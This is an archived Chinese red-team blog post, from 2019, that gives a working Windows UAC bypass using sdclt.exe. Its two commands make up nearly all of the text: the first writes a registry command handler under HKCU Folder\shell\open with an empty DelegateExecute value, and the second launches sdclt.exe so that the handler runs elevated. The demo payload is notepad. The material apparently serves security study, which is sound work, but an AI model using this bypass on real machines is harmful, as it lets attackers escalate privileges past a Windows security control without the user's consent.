---
title: sdclt_bypassuac
author: Demon
blog_name: Demon
blog_url: https://www.ggsec.cn/
source_url: https://www.ggsec.cn/sdclt-bypassuac.html
published_at: '2019-01-24'
archived_at: '2026-12-29'
category: 02-redteam-intranet
tags:
- windows
- ATT&CK
summary: <http://blog.sevagas.com/?Yet-another-sdclt-UAC-bypass> 写入注册表 触发
license: 版权归原作者所有
content_hash: sha256:42e262639e738d7f6df824eceec8b28155f02e8a984b33cc83fc705a1119f315
---

> **原文标题**：sdclt_bypassuac
> **作者 / 博客**：Demon（[Demon](https://www.ggsec.cn/)）
> **原文链接**：<https://www.ggsec.cn/sdclt-bypassuac.html>
> **发布日期**：2019-01-24 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

![enter description here](https://demonsec666.oss-cn-qingdao.aliyuncs.com/10BD30CAFCBA0B875B8BE96270F8D9FF.jpg)

![enter description here](https://demonsec666.oss-cn-qingdao.aliyuncs.com/05D985E4E5A59CB8958F23AFCC0AF815.jpg)

![enter description here](https://demonsec666.oss-cn-qingdao.aliyuncs.com/07B66516-E2C6-415A-910A-5E9800575FB1.png)

<http://blog.sevagas.com/?Yet-another-sdclt-UAC-bypass>

写入注册表

```stylus
reg add "HKCU\Software\Classes\Folder\shell\open\command" /d "cmd.exe /c notepad.exe" /f && reg add HKCU\Software\Classes\Folder\shell\open\command /v "DelegateExecute" /f
```

触发

```stylus
%windir%\system32\sdclt.exe
```
